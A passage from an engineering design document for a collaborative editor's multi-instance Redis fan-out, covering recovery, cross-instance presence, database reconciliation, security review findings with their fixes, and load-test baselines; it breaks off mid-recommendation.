| Metrics (`/metrics` `fanout`) | `busLost`, `resubscribes`, `resubscribeFailures`, `lastRecoveryMs`, `watchdogResets`, `heartbeatsSent`, `heartbeatsReceived`, `antiEntropyRounds` (requests actually sent), `syncRepairs` (catch-up answers that changed a document), `syncRetries`, `keyMismatch`, `keyMismatchEvents`. `keys` holds `activeKeyId`, `acceptedKeyIds`, up to 10 `unknownKeyPeers` and up to 10 `peersRejectingOurKey`: public key ids (§3.3) and instance ids only. No secret, MAC key or payload appears anywhere | §8.1 |
| Bus commands | `RedisBus` sets `commandTimeout: 2000`, so a blackholed connection fails publishes in 2 s instead of queueing them. `reconnect()` renews both connections | new |

**Not built, by decision (for owner review):** the "full resync after 3 failed delta rounds" of
§6.5. A delta from the requester's state vector already contains every struct beyond it and the
whole delete set (§6.5, "delta is as safe as full"). A full state carries the same content plus
what the requester already has. The only way a delta round fails here is a diff over
`maxDocumentBytes`, and a full resync would fail the same way. The retries above cover lost or
throttled answers.

**`INSTANCE_LEAVING`:** §8.4 placed it in M3. M2d uses it only to forget the peer and remove the
presence it owned, which the M2c presence rules already track per sender. Cross-instance
presence ownership remains M3.

### 16.2 Independent adversarial review (M2d) and fixes

The reviewer worked read-only on the uncommitted diff and wrote proofs of concept outside the
repository. Six findings; all are fixed, each with a regression test (`test/fanout/recovery.test.ts`,
"review findings") and mutations.

| # | Severity | Finding | Fix |
|---|---|---|---|
| E1 | High | A subscription dropped without the connection closing, or a half-open socket after a long blackhole, was never detected. Health stayed `ok`, and anti-entropy couldn't help: its requests and replies travel on the dead subscription. Reproduced: no edits and no heartbeats for 2 s while reporting `ok` | The watchdog (§16.1), plus TCP keepalive. Tested with the test bus (silent loss of everything, or of one channel; every publish failing) and with real Redis through the proxy: subscribers muted while the connection stays open, and a long blackhole. Two races found while building it were fixed: an echo arriving before its publish resolved, and a heartbeat published mid-resubscribe that could never echo |
| E2 | Medium | A document whose own subscribe failed while a resubscribe was running was marked healthy when that resubscribe succeeded. It then stayed unsubscribed for as long as it was loaded | The degraded state is derived from what is subscribed, so the tick retries |
| E3 | Medium | One key holder with one sender id could take all 8 reply slots a second by varying its state vector. A throttled honest request was never retried, so a first sync could miss peers' unsaved content | At most 3 slots per sender id; unanswered recovery requests are retried (§16.1). A key holder with many sender ids can still use the whole budget (T7, recorded in §15.2) |
| E4 | Low | The resync after a key mismatch cleared was dropped, not postponed, if it fell within the interval | Postponed |
| E5 | Low | Without the key, anyone able to publish could flip health to `key-mismatch` while naming a real peer's id. Recycling 256 fake senders every 15 s gave about 1 000 error lines a minute and forced cluster-wide resyncs. `GET /health` itself could trigger a resync, and a flood cleared the whole log-suppression table | A header claiming a live authenticated peer is ignored; at most 16 new unknown-key senders a minute; the mismatch-clear resync runs at most every 30 s; `/health` has no effects; a full log table forgets only expired entries, and when it is full of recent ones no new key is tracked |
| E6 | Low | A second-half delta was always sent, because every update carries the whole delete set. This doubled catch-up traffic and spent reply slots | Skipped when the responder lacks nothing; a deletion it lacks is still sent (tested) |
| nits | — | A doc mismatch (the barrier timeout is 2 s); `antiEntropyRounds` counted throttled rounds; unauthenticated `/health` exposed key ids and instance ids | Fixed: the doc; the counter now counts sent requests; the details moved to `/metrics` |

**Checked and found sound by the reviewer:** 12 instances reconnecting at once converged within
3 s. Loss and ready events overlapping at every point of a resubscribe never left the instance
stuck. Documents opening or closing during recovery are handled. Catch-up content always passes
validation, quarantine and replay checks and is never republished. Every table is bounded. No
secret appears in logs, `/health` or `/metrics`. `stop()` clears every timer.

### 16.3 Residual risks and limits

- **Detection time.** A silent loss is noticed within about 15 s on the control channel and within
  one anti-entropy round plus 15 s for a single document channel. Live edits from peers are
  delayed meanwhile. Nothing acknowledged is lost: each instance stores what its clients send.
- **False alarms.** A Redis that delays our own messages by more than 15 s triggers a reconnect
  and a resync. That is costly but correct, and counted in `watchdogResets`.
- **Mismatch groups.** While keys mismatch, users in different groups see each other's edits only
  after a reload or once the keys match (§3.5, as approved).
- **Unknown-key spoofing.** The sender and key id of an `unknown-key` message are unauthenticated.
  Anyone who can publish to Redis can still create up to 16 fake entries a minute (at most 256),
  making `/health` report `key-mismatch` and raising alerts. That gives no data access, and
  resyncs are limited to one every 30 s. Redis ACLs are a production requirement (D9).
- **Reply budget.** A key holder using many sender ids can still take a document's whole reply
  budget (T7, §15.2). Honest requests are retried 3 times, then wait for anti-entropy.
- **Not read back from the database.** ~~If an instance stores an acknowledged edit and crashes
  before publishing it, a peer that already holds the document doesn't read it back.~~ Resolved
  in M4: open documents reconcile with the database (§18.2, G4).
- **Peer table** bounded by the replay guard (1 024 senders).

### 16.4 Results (2026-12-16)

- Collab unit tests: 351/351 (20 files), run three times. Includes 37 M2d recovery tests and
  the receive-pipeline fuzz.
- Integration: 111/111 (10 files, real Postgres and Redis). The 10 M2d tests cover: Redis cut;
  a short blackhole; a long blackhole (watchdog); muted subscribers (watchdog); three instances
  reconnecting at once; an instance restart; unauthorized edits during recovery; mismatched keys;
  three-step rotation; recovery latency.
- Fan-out coverage gate: 100 % (1379/1379 statements, 761/761 branches, 238/238 functions,
  1158/1158 lines).
- Mutation checks:
  - M2d: 49/49 killed. Of these, 47 were killed in the full run; the other 2 (a failed publish not
    marked, the tick ignoring dirty documents) were killed once their test required zero
    watchdog resets.
  - M2c: rerun after the M2d changes, 53/53 killed.
- E2E: `revocation`, `collab`, `sessions`, `access`, `editor`, `templates` specs 30/30 (real
  stack, Edge).
- Typecheck, ESLint and Prettier clean.
- Measured:
  - Redis cut on one instance: converged 200–233 ms after Redis came back (several runs).
  - M2c baseline unchanged: 0.94–1.00 rows per edit; remote validation ≈ 0.05–0.1 ms on average.
  - 20 writers × 25 edits converge in 233–341 ms.

---

## 17. M3 as implemented (2026-12-16, branch `phase-5-m2ab-fanout-core`, DRAFT until reviewed)

M3 completes presence across instances (§4.4) and tests authorization and revocation across them
(plan §3.7). No migration, no dependency, no wire-format change, no backend or frontend change.

### 17.1 Behaviour, as built

| Area | As built |
|---|---|
| Who is there | A document that loads while peers hold it publishes `AWARENESS_QUERY` with its catch-up request. Before, it saw existing users only at their browsers' next renewal (up to 15 s). Measured: 78 ms after joining |
| Answers | A document answers presence queries at most once a second. A query inside that second now gets the answer when the second ends (one timer per document); before, it was dropped, and a third instance opening the document within the second saw nobody |
| Peer gone silent | When a peer is forgotten (3 heartbeat periods, 15 s), the presence it held is removed from every open document. Before, its users stayed until the y-protocols awareness timeout (30 s). Measured: removed 15.0 s after the peer stopped |
| Own bus lost | If the bus is still down one heartbeat period (5 s) after a loss, every peer's presence is removed, because its removals can no longer arrive. A blip shorter than that removes nothing, so cursors don't flicker. After the resubscribe, the presence query brings the live states back (≈ 1.3 s after Redis returned in the test). A single document channel caught by the watchdog loses its peers' presence at once |
| Presumed removals | An id removed without its owner saying so (bus lost, peer silent, or a local connection closing) is remembered with its owner and a *floor*: the lowest clock the owner can still send. For a peer, that is the last clock seen; for a local close, the browser's last clock (Hocuspocus's removal took that clock + 1). A state at or above the floor shows at once: its meta clock is rebased just below it, never deleted. A state below the floor (a delayed or replayed older state) is refused. A removal from anyone ends the presumption. At most 1 024 presumptions per document |
| Returning peer | A peer forgotten for silence whose heartbeat comes back (stalled, not restarted: a restart has a new sender id) is asked, in the documents where its users were removed here |
| Stale states | A remote state that Yjs ignores (its clock is older than one seen here) gives no ownership. Before, the id stayed claimed with nothing shown, which hid that user if their browser later appeared through another instance |
| Clock jumps | A remote clock more than 1 000 000 past the clock seen here (or past the floor) is refused, for states and removals alike. An honest browser adds one per change |
| Moved browser | When a browser moves to another instance (same Yjs client id), the instance it left publishes the removal of its old connection's state. The new instance answers that removal by re-sharing its own state (throttled), so the old instance shows the user again at once |
| Missed removals | Removals of local presence are remembered for 30 s (the awareness timeout) and published again with every presence answer: after a failed publish, a reconnect, a query. A peer that missed one (Redis dropped it, or it was cut off) would otherwise show a departed or revoked user until the timeout. At most 1 024 per document |
| Local removals | Decided by the state being gone, not by ownership. Hocuspocus removes a closing connection's states *before* Presence forgets that it owned them. Before, the id therefore stayed "published here" forever, and every later state for it from a peer was dropped (an M2c bug that M3's tests exposed) |
| Metrics | `awarenessStale`, `presenceRemoved` |

**Authorization and revocation across instances (plan §3.7, tested):**
- A user revoked while connected to two instances is closed on both. Their presence disappears
  everywhere.
- Writes sent after the revocation, through either instance while the backend is still
  deciding, never land on any instance. This reuses the Phase 4 message gate per connection.
- A user revoked while one instance is cut off from Redis is never shown again there, and can't
  come back through it (denied by the backend on connect).
- A reader keeps presence (as on one instance); losing access removes it everywhere.
- **Residual window, measured:** revoked user closed on both instances within 14 ms of the
  revocation message; presence gone on every instance within 31 ms. An instance trusts its peers'
  enforcement for what they relay (§4.4, §5.4): a remote state for a revoked user can reach an
  instance only in the milliseconds before the peer that owns it processes the revocation.

### 17.2 Independent adversarial review (M3) and fixes

The reviewer worked read-only on the uncommitted change and wrote proofs of concept outside the
repository (all three reproduced). Six findings; all are fixed, each with a regression test in
`test/fanout/presence.test.ts` ("review findings") and mutations.

| # | Severity | Finding | Fix |
|---|---|---|---|
| F1 | Medium | A key holder could crash an instance. The first version deleted a presumed id's meta clock before applying its state; a state with clock 0 is then ignored, the meta stays missing, and Hocuspocus's awareness flush (outside the fan-out's guard) threw on encoding that id | The meta is rebased below the accepted state, never deleted. A state below the floor (clock 0 included) is refused |
| F2 | Medium | After a presumption cleared an id's owner, a key holder could claim it with clock 2⁵⁰ and remove it, hiding that user on the instance until a reload | Clock jumps over 1 000 000 refused (states and removals, presumed or not) |
| F3 | Low–medium | Without the key: a delayed older state could bring back a user who had just left or been revoked, for up to 30 s, because a presumption accepted any clock and lasted until a state came | The floor (above), and a removal ends a presumption |
| F4 | Low | Every bus blip made every remote cursor disappear and reappear | Removal only if the bus is still down after one heartbeat period |
| F5 | Nit | A peer that came back after a stall was never asked; its users reappeared only at their renewals | Asked when its heartbeat returns, where its users were removed |
| F6 | Nit | A postponed answer was sent even right after an immediate one | Answering clears the postponed one |

**Checked and found sound by the reviewer:**
- Without the key, replays are stopped by the per-sender sequence and the 30 s window. An
  attacker can't force re-shares; at most it can drop or delay messages.
- Re-shares are throttled; a re-share loop between two instances ends by itself.
- Every table and timer is bounded and cleared on close and `stop()`.
- Ids owned by local connections can't be taken over.
- Ghosts without the key are capped at 30 s by the awareness timeout, which still runs on the
  server.
- Queries arriving during a load are covered by the loading instance's own query.

### 17.3 Residual risks and limits

- **Trust in peers (unchanged, §4.4).** A key holder can show any user as present, within the
  per-sender caps. It can also hide a user with a state at the floor followed by a removal, until
  their browser's next renewal (≤ 15 s), not permanently (F2).
- **Detection times.** A crashed or silent peer's users disappear after 15 s. During a bus
  outage, peers' cursors freeze for up to one heartbeat period before they are removed.
- **Moved browser during an outage.** If a browser moves while the instance it left is cut off
  from Redis, the users there see it again only after that instance's resubscribe.
- **Presence, not content.** None of this affects document content or its guarantees (§15, §16).

### 17.4 Results (2026-12-16)

- Collab unit tests: 371/371 (21 files). The new `test/fanout/presence.test.ts` has 20 tests:
  who is there; cleanup on bus loss, silence and a silent channel; missed removals; a moved
  browser; stale, duplicated, delayed, reordered and spoofed states; bounds; review findings.
- Integration: 121/121 (11 files, real Postgres and Redis). The new
  `test/integration/presence-fanout.test.ts` has 10 tests: a newly opened document; three
  instances with users joining and leaving; a moved browser; Redis cut; a silent instance;
  revocation on two instances (window measured); writes after a revocation while the backend
  decides; revocation while one instance is cut off; a reader; key-holder spoofs over real Redis.
- Fan-out coverage gate: 100 % (1456/1456 statements, 805/805 branches, 247/247 functions,
  1228/1228 lines).
- Mutation checks (M3): 35 mutations, 34 killed. The survivor ("meta deleted instead of
  rebased", F1) is equivalent: y-protocols never applies a clock-0 state for an unknown id, and
  honest clocks start at 1, so every floor is at least 1. Above the floor, deleting the meta and
  rebasing it lead to the same state. The rebase stays as the form that can't leave a missing
  meta. Seven survivors of the first runs were killed by tightened tests (one exposed the M2c
  bug in the "Local removals" row above).
- Typecheck, ESLint and Prettier clean.
- Measured (one local run, Windows laptop, Docker Postgres and Redis):
  - existing presence shown on a newly opened document 78 ms after joining;
  - presence back 1.3 s after Redis returned;
  - a silent instance's users removed after 15.0 s;
  - revocation on two instances: closed in 14 ms, presence gone everywhere in 31 ms.

---

## 18. M4 as implemented: failure recovery, resilience and guarantees (2026-12-16, DRAFT until reviewed)

M4 addresses the four M2 limitations the owner listed, and tests failures with real process
kills. No migration, no dependency, no wire-format change, no new infrastructure. One option and
one behaviour change need the owner's approval (§18.5).

### 18.1 Guarantees: what is promised, and only that

Terms: an edit is **acknowledged** when the instance its client is connected to has committed it
to PostgreSQL and sent the acknowledgement that shows "Saved" (Phase 3 persistence, unchanged).
**Failures end** when Redis is reachable from every instance, the database and backend are up,
and no instance is crashing.

| # | Guarantee | Conditions | Evidence |
|---|---|---|---|
| G1 | **Durability.** An acknowledged edit is in the database, whatever fails afterwards (instance crash, Redis outage, backend outage) | PostgreSQL keeps committed rows (its own durability) | Unchanged since Phase 3: the acknowledgement is sent only after the commit. Tested with real kills at random points of a burst (5 runs), a kill after storing but before publishing, a 20 s Redis outage with 100 tracked edits |
| G2 | **No loss of unacknowledged edits a client still holds.** An edit not yet acknowledged stays in the client and is resent on reconnect, to any instance | The client is not closed before reconnecting (a closed tab loses its unacknowledged edits, as on one instance) | Kill after publishing but before storing (the database blocked through a proxy); random kills: every edit typed, acknowledged or not, ends up stored |
| G3 | **Convergence of open copies.** Once failures end, every instance holding the document reaches the content of the database plus whatever its own clients are still sending | Within the bounds of §18.2; keys match (with mismatched keys, §3.5 applies: convergence after reload or once keys match) | Outage, reconnect, restart and kill tests; anti-entropy (60 s) as the last resort |
| G4 | **Stored but unpublished edits reach open copies.** If an instance stores an edit that never reaches its peers (it crashed, lost Redis, or unloaded the document while its publishes failed), every instance holding the document reads it from the database: at once when the instance leaves or is treated as silent, otherwise within one anti-entropy period (`COLLAB_FANOUT_ANTI_ENTROPY_MS`, 60 s by default) | The database is reachable from the reader (failed reads are retried with backoff, and health says `catching-up` meanwhile) | Real kill after storing, with Redis cut first: one edit stored before the peer forgot the victim, one after. Both reached the peer, the second 4.9 s after the kill (anti-entropy set to 5 s). A document unloaded while its publishes failed: read back by the peer. No duplicate rows from read-back (row count checked) |
| G5 | **Health tells what the instance can know.** `/health` reports `ok` only when this instance has nothing known to be missing: no unrepaired failed publish; no catch-up awaiting an answer, or out of retries while other instances hold the document (or while that can't be checked); no update waiting for content; no read of stored state pending after a peer left or went silent; no failing reads. Otherwise `catching-up`, `bus-down` or `key-mismatch` | Health is per instance. An instance can't know about an edit a peer stored and never published until it reads the database: at the latest the next round (G4). An instance whose dirty document was unloaded no longer tracks it; the peers' reconciliation repairs it (G4) | Unit tests per condition; integration: B's health sampled every 50 ms after recovery never says `ok` before the peer has its edit |

**Not guaranteed:**
- **Edit visibility latency** during failures: peers may see an edit only after recovery
  (§18.2 gives the measured bounds).
- **Presence** follows M3 (§17), not these guarantees.
- **A closed tab's unacknowledged edits** are lost. This is Phase 3 behaviour.
- **An instance that is cut off from Redis forever** does not converge with its peers. Each side
  stores what its own clients send, so nothing is lost, and both converge in the database.
  Clients that move or reload see the merged result.

### 18.2 What M4 changed

| M2 limitation | As built in M4 |
|---|---|
| 1. A silent subscription loss could take ≈ 15 s to detect | The watchdog runs on its own clock (every `watchdogMs`/3, at most every second), after the poll phase, so echoes that already arrived are read first. An idle control channel with no echo for half the limit is probed with an extra heartbeat. A missing echo counts after `watchdogMs` (`COLLAB_FANOUT_WATCHDOG_MS`, default 3 s, 1–60 s), or after three heartbeat periods if that is shorter. A round that finds the event loop itself stalled by more than half the limit (GC, a large merge) gives every awaited echo a fresh window instead of reconnecting (`watchdogStalls`). Measured: a silent loss noticed after 4.6 s with the defaults (was ≈ 15–20 s) |
| 2. A crash between persist and publish left peers stale until they unloaded the document | **Reconciliation with the database.** Each open document keeps a mark in the update log. It reads what was stored after the mark: at load (to set the mark), every anti-entropy round, and at once when a peer leaves or is treated as silent. `DocumentStore.readSince` runs one snapshot-isolated, read-only transaction with a 10 s statement timeout. It returns the rows after the mark, or everything if compaction folded rows past the mark. Identity values can commit out of order, so the mark only moves past rows older than 10 s; newer rows are read again next time, which is a no-op. The state is applied with a new origin that is neither republished nor stored again. Limits: one read per document every 5 s (backoff to 60 s after failures), 4 at once, and a slot is held until the query itself ends. Content that breaks the content rules is applied as on a load, and logged. Deferred updates are rechecked afterwards. **Introductions:** an instance answers a heartbeat from an unknown peer with its own (at most once a second, postponed rather than dropped), so peers know each other within milliseconds. The kill test found this gap |
| 3. Recovery could report healthy while peers miss updates | New health state `catching-up` (G5). Before, a catch-up that exhausted its retries was dropped silently. Now, if Redis says other instances subscribe to the document (`PUBSUB NUMSUB`), or that check fails, the document stays **unsynced** until a reply comes. Anti-entropy clears it when the instance is alone. A reply during the check wins |
| 4. Outages must not lose acknowledged edits | Already true (G1). M4 adds the proof: real kills, a 20 s outage with 100 tracked edits, Redis down at startup, a backend outage, a restart while others edit, and key rotation while cut off. G4 closes the remaining visibility gap |

**Metrics:** `readBacks`, `readBackRepairs`, `readBackFailures`, `readBackInvalid`,
`watchdogProbes`, `watchdogStalls`.

### 18.3 Independent adversarial review (M4) and fixes

The reviewer worked read-only on the first M4 version. One proof of concept, outside the
repository, reproduced finding 1. That version read stored state only when a peer was forgotten
for silence, and skipped the goodbye while changes were unpublished. The rework above replaced
both.

| # | Severity | Finding | Fix |
|---|---|---|---|
| R1 | High | `stop()` never saw dirty documents in production: Hocuspocus unloads them first. An unload with failed publishes lost the dirty mark at any time, so a peer holding the document stayed stale while both reported `ok` | Reconciliation every round and on goodbye (G4). The goodbye is always sent. Test: an unload during failed publishes, read back by the peer |
| R2 | High | Reads happened once per forgotten peer. Edits that peer stored afterwards, or a peer never heard at all, were never read | Reconciliation every round, with a mark. Test: an edit stored after the peer forgot the victim, read back after the kill |
| R3 | Medium–high | A failed read was never retried, and health went back to `ok` | Retry with backoff; health `catching-up` while reads fail. Test |
| R4 | Medium | Every open document did a full load per forgotten peer: (N−1)·M full loads per crash, and again on every flap | Incremental reads from the mark (full only after compaction past it). `again` only while a read runs |
| R5 | Medium | The read timeout did not cancel the query; read-backs could take the whole pool | Slot held until the query ends; statement timeout 10 s in the transaction |
| R6 | Medium | A 3 s watchdog could mistake an event-loop stall for a loss and start reconnect storms | Stall detection, checking after the poll phase, `COLLAB_FANOUT_WATCHDOG_MS`. Test with a 900 ms synchronous stall |
| R7 | Low–medium | Persistence stored read-back state again (the comment claimed otherwise) | Own origin, ignored by Persistence. Integration test counts rows |
| R8 | Low | Read-back content skipped the content rules | Checked: applied as on a load, logged and counted |
| R9 | Low | NUMSUB failing after retries left health `ok` | Assumed shared, so `catching-up`. Test. Pre-existing gaps kept as limits (§18.4) |
| R10 | Low | A read-back did not recheck deferred updates; it used `Y.applyUpdate` rather than the test hook | Both fixed; test |
| R11 | Nit | Probes raise control traffic; a pointless extra read while waiting | Traffic noted (§18.4); `again` only while running |
| Tests | — | Weak assertions: no baseline for "not republished"; health accepting `bus-down`; a store before the forget; fragile exact counts | Rewritten: baseline count, health sampling, store after the forget, row count. The introduction test runs with a 60 s heartbeat, and its counts are exact for that reason |

The reviewer found these sound: the room's document id in `readStored`; snapshot isolation
against compaction; timers cleared on close and stop; the bounded queue; the throttled
introductions; the reply counter; the order of health states; M3 presence on forget.

### 18.4 Residual risks and limits

- **Visibility, not durability.** An edit a peer stored but never published shows on other
  instances within one anti-entropy period (60 s by default). It shows at once if the peer is
  seen to leave or go silent.
- **Database load.** Every open document on every instance runs one small read-only transaction
  per anti-entropy round, plus the rows stored since its mark (re-read while younger than 10 s).
  M5 measures this.
- **Out-of-order commits over 10 s.** An append whose transaction commits more than 10 s after it
  started could be skipped by reconciliation. Appends are single-row transactions; the database
  timeout bounds them in practice. The edit stays durable and is loaded on the next load.
- **What health can't see.**
  - The first reply from any peer clears a catch-up, even if another, silent peer holds the
    missing updates (G4 covers stored ones).
  - A peer quarantined, or refused for clock skew, has its updates dropped; health shows only the
    rejection counters.
  - Both predate M4.
- **Probe traffic.** With the defaults, an idle instance sends a heartbeat about every 2 s rather
  than every 5 s. These are small control messages, N² deliveries.
- **Trust in the database.** Read-back trusts stored content as a load does.


### 18.5 Decisions for the owner

1. **Reconciliation with the database [Proposed, built].** The read path above is how G4 is
   met. Open documents now read the update log once per anti-entropy round, which is a new,
   bounded load on PostgreSQL (§18.4). No migration, no new index: it uses
   `document_updates_doc_seq_idx`. The alternative was a control message announcing "stored,
   read back", but it cannot help when the instance that stored the edit is the one cut off.
2. **`COLLAB_FANOUT_WATCHDOG_MS` [Proposed, built].** A new option, default 3 s. The detection
   limit was three heartbeat periods (15 s).
3. **Probe and introduction heartbeats [Proposed, built].** They add control traffic (§18.4).

### 18.6 Results (2026-12-16)

- Collab unit: 387/387 (21 files). The "M4" block in `test/fanout/recovery.test.ts` has 18
  tests: probes and watchdog stalls; introductions; reads on silence, goodbye, the round and
  load; deduplication, gap, concurrency and backoff; closed documents; content rules; deferred
  recheck; each health condition alone; unsynced; NUMSUB failing.
- Integration: 134/134 (12 files, real Postgres and Redis).
  - New `test/integration/resilience.test.ts`, 11 tests, with real process kills
    (`test/support/process.ts`, TerminateProcess on Windows):
    - Redis down at startup;
    - a 20 s outage with 100 tracked edits;
    - silent loss detection;
    - health never `ok` early;
    - killed after storing and before publishing (stores before and after the forget);
    - unload with failed publishes;
    - killed after publishing and before storing (the database blocked through a proxy);
    - 5 random-kill runs;
    - kill and restart while others edit;
    - backend down;
    - key rotation while cut off.
  - `readSince` against real Postgres: settling and compaction (2 tests).
- Fan-out coverage gate: 100 % (1595/1595 statements, 882/882 branches, 265/265 functions,
  1350/1350 lines).
- Mutation checks (M4):
  - 53 mutations of `fanout.ts`, `store.ts` and `extension.ts`, all killed. Seven survivors of
    the first run were killed by isolating tests; one equivalent mutant was removed by
    simplifying the code.
  - One integration mutant ("no introduction") survives only at default settings, where the
    1.5 s idle probe also introduces an instance; the unit test kills it.
- End to end (real backend, collab and web, Edge): `revocation`, `collab`, `sessions`, `access`,
  `editor`, `templates` specs 32/32.
- Typecheck, ESLint and Prettier clean.
- Measured (one local run, Windows laptop, Docker Postgres and Redis; not production figures):

| Measurement | Result |
|---|---|
| Silent subscription loss noticed (defaults) | 4.6–4.8 s (was ≈ 15–20 s) |
| Converged after a 20 s outage, 100 edits on two instances | 1.05–1.09 s after Redis returned |
| Crashed instance's last stored edit reached a peer (anti-entropy 5 s) | 4.9 s after the kill |
| Random kills: acknowledged edits stored | 5/5 runs, every acknowledged edit (0–36 per run) and every resent one |
| Silent peer forgotten (and its presence removed) | 15–20 s (checked once per heartbeat) |

## 19. M5 as implemented: load harness and performance baseline (2026-12-17, DRAFT until reviewed)

M5 measures; it changes no behaviour. No dependency, migration or infrastructure was added, and
nothing was optimised. Every figure below comes from **one Windows laptop** (Intel i5-1135G7,
4 cores / 8 threads, 16 GiB; Node 22.17.1; JDK 21.0.13; Postgres and Redis in Docker Desktop).
Clients, the fake backend and the harness share one Node process. These are **local baselines
for comparison between versions, not production capacity**.

### 19.1 What was built

- **`/metrics` additions** (`src/stats.ts`, `src/metrics.ts`, `src/fanout/fanout.ts`):
  - `persistMs`, `fanout.deliveryLagMs` (envelope `sentAt` to receipt, UPDATE messages; wall
    clocks, so skew between hosts shows in it) and `fanout.validateMs`: nearest-rank
    percentiles of the last 2 048 samples, count and maximum of all;
  - `process`: RSS, heap, CPU time, and event-loop delay and utilization **since the previous
    read** (the delay histogram has a floor of the timer resolution, ≈ 15 ms on Windows).
  - No content, names, tokens or keys. Sampling only; no code path changed.
- **The harness** (`apps/collab/load/`, not shipped): `npx tsx load/run.ts [smoke|full]
  [scenario…]`.
  - Real collab instances (separate processes in `full`, with the **production** persistence
    and fan-out timings: debounce 500/2 000 ms, remote store delay 2 000 ms, recheck 60 s), real
    Postgres and Redis, real WebSocket clients (`TestClient`), the fake backend of the
    integration tests, and the backend's **signed revocation heartbeat every second**.
  - Propagation: each edit carries a token, every other client records when it sees it; the
    expected and missing counts are reported with the percentiles.
  - Acknowledgement latency (edit → the `persisted` message that covers it), per-instance CPU,
    memory and event loop, Redis server CPU, commands and bytes (`INFO`), stored rows and bytes.
  - Scenarios: Redis round trip, 40 documents × 5 users on 1, 2 and 3 instances, 30 writers on
    one document (steady and bursty), a 3 MB document, ≈ 1 MiB updates (plain and the M2
    marked case), presence, a 200-client reconnect storm, a 15 s Redis outage, an instance
    killed (TerminateProcess) under load, a catch-up flood, 1 000 documents per instance,
    50 editors + 150 readers on one document, a 5-minute session.
  - `load/validate-bench.ts`: validation cost by update shape.
  - Results are written to `load/results/` (ignored by git).
- **CI smoke**: `test/integration/load-smoke.test.ts` runs the `smoke` profile (in-process,
  small) for 5 scenarios and checks convergence, no missing propagation, no lost edit after an
  outage, no storm failure, and generous latency limits.
- **Backend measurement**: `RevocationThroughputMeasurement` (JUnit, off unless
  `-Dsyncspace.measure=true`, needs the local Redis): signing cost and the publisher queue
  under bursts.

### 19.2 Baseline (full profile, 2026-12-17)

All runs converged; **no expected propagation sample was missing in any scenario**, and no
acknowledged edit was missing from the database after the outage or the kill.

| Scenario | Propagation p50 / p95 / p99 (ms) | Acknowledged p50 / p95 / p99 (ms) | Per instance CPU · RSS max · loop delay p99 (worst second) |
|---|---|---|---|
| 40 docs × 5 users, 1 instance, 200 edits/s | 2.0 / 6.0 / 11.9 | 1 026 / 2 145 / 2 350 | 25 % · 147 MiB · 80 ms |
| same, 2 instances | 3.3 / 7.8 / 23.3 | 757 / 2 006 / 2 281 | 25–26 % · 144 MiB · 44 ms |
| same, 3 instances | 3.9 / 10.7 / 50.4 | 571 / 1 586 / 2 068 | 25–26 % · 144 MiB · 54–130 ms |
| 30 writers, one document, steady | 9.7 / 36.1 / 51.1 | — | 13 % · 148 MiB · 25 ms |
| 30 writers, bursts of 600 edits | 38.5 / 108 / 143 | — | 8 % · 144 MiB · 25 ms |
| 1 000 documents and 2 000 connections per instance (2 instances), 100 edits/s | 3.3 / 9.9 / 210 | 529 / 568 / 923 | 26 % · 241 MiB · 238 ms |
| 50 editors + 150 readers, one document (**harness-bound**, see 19.4) | 162 / 669 / 962 | 1 470 / 2 718 / 3 339 | 12–13 % · 144 MiB · 65 ms |
| 5-minute session, 20 documents | 3.0 / 4.9 / 5.8 | — | 4.5 % · RSS 123→132 and 96→106 MiB |
| Presence, across instances (100 samples) | 3.7 / 5.2 / 7.6 | — | — |

| Other measurement | Result |
|---|---|
| Redis publish→receive, 200 B / 64 KiB | p50 0.4 / 50 ms, p99 0.9 / 69 ms |
| Fan-out delivery lag (envelope to receipt), 3 instances | p50 1–2 ms, p99 43–51 ms |
| Validation of a peer's update (normal edits) | p50 0.03 ms, p99 ≤ 0.4 ms |
| Persistence (one append) | p50 5.8–6.7 ms, p99 34–154 ms |
| Rows appended per edit (1 / 2 / 3 instances) | 0.11 / 0.32 / 0.56 (≤ instances, D4); 2.0 at 1 000 docs (one edit per document per batch) |
| Stored footprint per edit (snapshot + log, after the run) | 20 / 44 / 68 bytes |
| Redis server CPU, worst scenario | 3.6 % (≈ 200 commands/s, 198 KiB/s out) |
| 3 MB document: first open on a second instance / a second client | 178 ms / 53 ms |
| ≈ 900 KB plain update: to a client on the other instance; validation | 61 ms; 2.8 ms |
| ≈ 972 KB marked update (M2 case): same | 229 ms; 22 ms (M2 measured 72 ms) |
| Reconnect storm, 200 clients at once | all resynced, p50 730 ms, max 1.72 s; 116 authorizations/s |
| 15 s Redis outage, 4 writers × 5 documents | converged 1.32 s after Redis returned; 0 lost |
| Instance killed under load (3 instances) | clients moved in ≤ 49 ms; a marker everywhere 74 ms after the kill; 0 lost |
| Opening 2 000 connections per instance | 46 s at 10 concurrent opens (harness-paced) |

Validation by shape (`load/validate-bench.ts`, empty target, median of 15 after 3 warm-ups;
validation is synchronous, so this is event-loop time):

| Shape | Bytes | Validate p50 / p95 (ms) | Throughput | Apply p50 (ms) |
|---|---|---|---|---|
| plain text, one paragraph | 1 000 050 | 3.1 / 18 | 323 MB/s | 2.0 |
| M2 case: 200 marked paragraphs | 1 023 780 | 16 / 32 | 64 MB/s | 9.2 |
| 4 000 / 8 000 / 16 000 small paragraphs | 0.25 / 0.49 / 0.99 MB | 103 / 185 / **371** | 2.4–2.7 MB/s | 55 / 122 / 234 |
| formatting changing on every character, 5 000 / 10 000 / 20 000 chars | 0.23 / 0.47 / 0.96 MB | 150 / 311 / **599** | 1.5 MB/s | 69 / 132 / 294 |
| lists nested 200 deep | 816 981 | 6.3 (refused: too deep) | — | — |

Backend revocation signing (`RevocationThroughputMeasurement`, SunEC Ed25519, one thread):

| | Quiet machine | While the load harness ran |
|---|---|---|
| Cold (first 200 signatures) | 3.3 ms each | 3.8 ms |
| Warm | 1.15 ms p50, 2.7 ms p99: **≈ 750 signatures/s** | 4.2 ms p50: ≈ 234/s |
| `Signature.getInstance` + `initSign` per call vs one initialised `Signature` | 1.48 vs 1.44 ms: not the cost | — |
| Publisher (sign + Redis publish, one worker), bursts of 1 000 / 3 000 events from 8 threads | drained at ≈ 298 events/s: 3.4 s / 10.1 s; max queue depth 995 / 2 996 (capacity 10 000); 0 dropped | 125 / 82 events/s |

### 19.3 The M2 findings, investigated

1. **≈ 1 MiB update validated in 72 ms.** The M2 case now measures 16–22 ms. It was not the
   worst case: updates of the same size made of many small items cost **≈ 370 ms (small
   paragraphs) to ≈ 600 ms (per-character formatting)** of blocked event loop, and applying them
   costs as much again. Validation runs at 1.5–2.7 MB/s for dense structure; the 1 MiB byte
   limit is therefore not a time limit. Every client with edit access can send such an update,
   one per message. **Recommendation (owner decision, §19.5):** bound the number of items per
